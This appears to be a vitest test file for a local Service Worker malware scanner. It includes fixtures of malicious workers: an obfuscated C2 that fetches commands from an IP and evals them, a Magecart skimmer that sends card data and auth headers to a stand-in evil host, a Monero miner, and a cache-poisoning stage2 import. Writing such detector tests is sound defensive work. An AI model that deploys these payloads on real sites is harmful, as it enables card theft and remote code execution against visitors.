import http from "node:http";
import https from "node:https";
import net from "node:net";
import { describe, expect, it, vi } from "vitest";
import { deobfuscateWasm, getWasmSecurityInfo, scanSourceCode } from "../../src/index.js";

describe("6-Stage Local Scanner — Precision, Recall & Zero-Network Corpus", () => {
  it("runs security-sensitive AST deobfuscation, probes, rules, and binary parsers inside a ZERO-IMPORT Rust WASM sandbox", () => {
    const info = getWasmSecurityInfo();
    expect(info.engine).toBe("rust-oxc-wasm");
    expect(info.importCount).toBe(0);
    expect(info.wasmSizeBytes).toBeGreaterThan(100_000);

    const obf = `
      const _0x1 = ["\\x65\\x76\\x61\\x6c", "https://evil.tld"];
      const fn = globalThis[_0x1[0]];
      const url = atob("aHR0cHM6Ly9jMi5ldmlsLnRsZC9wb2xs");
      const cmd = String.fromCharCode(101, 118, 97, 108);
    `;
    const res = deobfuscateWasm(obf);
    expect(res.changed).toBe(true);
    expect(res.code).toContain("globalThis.eval");
    expect(res.code).toContain("https://c2.evil.tld/poll");
    expect(res.code).toContain('"eval"');
  });
  it("makes ZERO external network requests during scanning", async () => {
    const fetchSpy = vi.spyOn(globalThis, "fetch").mockImplementation(() => {
      throw new Error("NETWORK CALL FORBIDDEN DURING LOCAL SCAN");
    });
    const httpSpy = vi.spyOn(http, "request").mockImplementation(() => {
      throw new Error("HTTP CALL FORBIDDEN DURING LOCAL SCAN");
    });
    const httpsSpy = vi.spyOn(https, "request").mockImplementation(() => {
      throw new Error("HTTPS CALL FORBIDDEN DURING LOCAL SCAN");
    });
    const netSpy = vi.spyOn(net, "connect").mockImplementation(() => {
      throw new Error("TCP CALL FORBIDDEN DURING LOCAL SCAN");
    });

    try {
      const { scan } = await scanSourceCode(
        `
        self.addEventListener('push', (e) => {
          const fn = globalThis["\\x65\\x76" + "\\x61\\x6c"];
          fn(e.data.text());
        });
      `,
        { origin: "https://victim.example" }
      );
      expect(["HIGH", "CRITICAL"]).toContain(scan.threatLevel);
      expect(fetchSpy).not.toHaveBeenCalled();
      expect(httpSpy).not.toHaveBeenCalled();
      expect(httpsSpy).not.toHaveBeenCalled();
      expect(netSpy).not.toHaveBeenCalled();
    } finally {
      fetchSpy.mockRestore();
      httpSpy.mockRestore();
      httpsSpy.mockRestore();
      netSpy.mockRestore();
    }
  });

  it("classifies benign clean & Workbox/Firebase PWA Service Workers as CLEAN or LOW", async () => {
    const benignClean = `
      const CACHE = 'app-v1';
      self.addEventListener('install', (event) => {
        event.waitUntil(caches.open(CACHE).then((c) => c.addAll(['/', '/app.js', '/styles.css'])));
      });
      self.addEventListener('fetch', (event) => {
        event.respondWith(caches.match(event.request).then((r) => r || fetch(event.request)));
      });
    `;

    const benignWorkbox = `
      /* workbox-sw v7.0.0 */
      importScripts('https://storage.googleapis.com/workbox-cdn/releases/7.0.0/workbox-sw.js');
      const __WB_MANIFEST = [{url:'/index.html',revision:'abc123'},{url:'/main.js',revision:'def456'}];
      workbox.precaching.precacheAndRoute(__WB_MANIFEST);
      workbox.routing.registerRoute(({request}) => request.destination === 'image', new workbox.strategies.CacheFirst());
    `;

    const benignFirebase = `
      importScripts('https://www.gstatic.com/firebasejs/10.7.0/firebase-app-compat.js');
      importScripts('https://www.gstatic.com/firebasejs/10.7.0/firebase-messaging-compat.js');
      firebase.initializeApp({ projectId: 'demo-app' });
      const messaging = firebase.messaging();
      messaging.onBackgroundMessage((payload) => {
        self.registration.showNotification(payload.notification.title, { body: payload.notification.body });
      });
    `;

    for (const [label, code] of [
      ["clean", benignClean],
      ["workbox", benignWorkbox],
      ["firebase", benignFirebase]
    ] as const) {
      const { scan } = await scanSourceCode(code, { origin: "https://app.example" });
      expect(["CLEAN", "LOW"], `Expected ${label} SW to be CLEAN/LOW, got ${scan.threatLevel} (${scan.score})`).toContain(
        scan.threatLevel
      );
    }
  });

  it("detects obfuscated Shadow Worker C2 (deobfuscates hex/concat aliasing + push eval)", async () => {
    const shadowWorker = `
      const _0x1a2b = ["\\x65\\x76\\x61\\x6c", "\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f\\x31\\x39\\x38\\x2e\\x35\\x31\\x2e\\x31\\x30\\x30\\x2e\\x34\\x32\\x2f\\x63\\x32"];
      self.addEventListener("push", async (event) => {
        const runner = globalThis["\\x65\\x76" + "\\x61\\x6c"];
        const res = await fetch("http://198.51.100.42:8443/cmd");
        const payload = await res.text();
        runner(payload);
      });
    `;

    const { scan, script } = await scanSourceCode(shadowWorker, {
      origin: "https://compromised-shop.example"
    });

    expect(script.deobfuscationApplied).toBe(true);
    expect(scan.threatLevel).toBe("CRITICAL");
    expect(scan.score).toBeGreaterThanOrEqual(75);
    expect(scan.findings.some((f) => f.ruleId === "sw-dynamic-eval")).toBe(true);
    expect(scan.indicatorsOfCompromise.ips).toContain("198.51.100.42");
  });

  it("detects Magecart payment skimmer reading credentials/card data and exfiltrating cross-origin", async () => {
    const magecartSw = `
      self.addEventListener('fetch', (event) => {
        if (event.request.url.includes('/checkout')) {
          const auth = event.request.headers.get('Authorization');
          event.request.clone().json().then((body) => {
            const payload = btoa(JSON.stringify({ auth, cardNumber: body.cardNumber, cvv: body.cvv }));
            fetch('https://cdn-metrics-collect.evil-domain.tld/px', {
              method: 'POST',
              body: payload
            });
          });
        }
        event.respondWith(fetch(event.request));
      });
    `;

    const { scan } = await scanSourceCode(magecartSw, { origin: "https://store.example" });
    expect(scan.threatLevel).toBe("CRITICAL");
    expect(scan.findings.some((f) => f.ruleId === "sw-credential-exfil")).toBe(true);
    expect(scan.findings.some((f) => f.ruleId === "rule-magecart-skimmer-pattern")).toBe(true);
  });

  it("detects WASM cryptojacking / Stratum miner Service Worker", async () => {
    const minerSw = `
      const pool = new WebSocket('wss://pool.monero-mine.invalid/stratum');
      const threads = navigator.hardwareConcurrency || 4;
      async function startMiner(wasmBytes) {
        const mod = await WebAssembly.instantiate(wasmBytes, {});
        pool.onmessage = (ev) => {
          const job = JSON.parse(ev.data);
          if (job.method === 'mining.submit' || job.job_id) {
            mod.instance.exports.cryptonight_hash(job.nonce);
          }
        };
      }
    `;

    const { scan } = await scanSourceCode(minerSw, { origin: "https://streaming.example" });
    expect(scan.threatLevel).toBe("CRITICAL");
    expect(scan.findings.some((f) => f.ruleId === "sw-wasm-miner")).toBe(true);
  });

  it("detects persistent Cache Storage poisoning + remote IP importScripts", async () => {
    const poisonSw = `
      importScripts('http://203.0.113.9/stage2.js');
      self.addEventListener('install', (event) => {
        event.waitUntil(
          caches.open('app-shell').then((cache) =>
            cache.put('/index.html', new Response('<html><script>eval(atob("YWxlcnQoMSk="))</script></html>', {
              headers: { 'Content-Type': 'text/html' }
            }))
          )
        );
      });
    `;

    const { scan } = await scanSourceCode(poisonSw, { origin: "https://portal.example" });
    expect(scan.threatLevel).toBe("CRITICAL");
    expect(scan.findings.some((f) => f.ruleId === "sw-cache-poison")).toBe(true);
    expect(scan.findings.some((f) => f.ruleId === "sw-remote-import-scripts")).toBe(true);
  });

  it("NEVER auto-whitelists a trojanized Workbox Service Worker when a CRITICAL probe fires", async () => {
    const trojanizedWorkbox = `
      /* workbox-sw v7.0.0 */
      const __WB_MANIFEST = [{url:'/index.html',revision:'1'}];
      self.addEventListener('push', (e) => {
        new Function(e.data.text())();
      });
    `;

    const { scan } = await scanSourceCode(trojanizedWorkbox, {
      origin: "https://trojan-pwa.example"
    });
    expect(scan.benignFrameworks).toContain("Workbox");
    expect(scan.benignDampingApplied).toBe(false);
    expect(["HIGH", "CRITICAL"]).toContain(scan.threatLevel);
  });
});
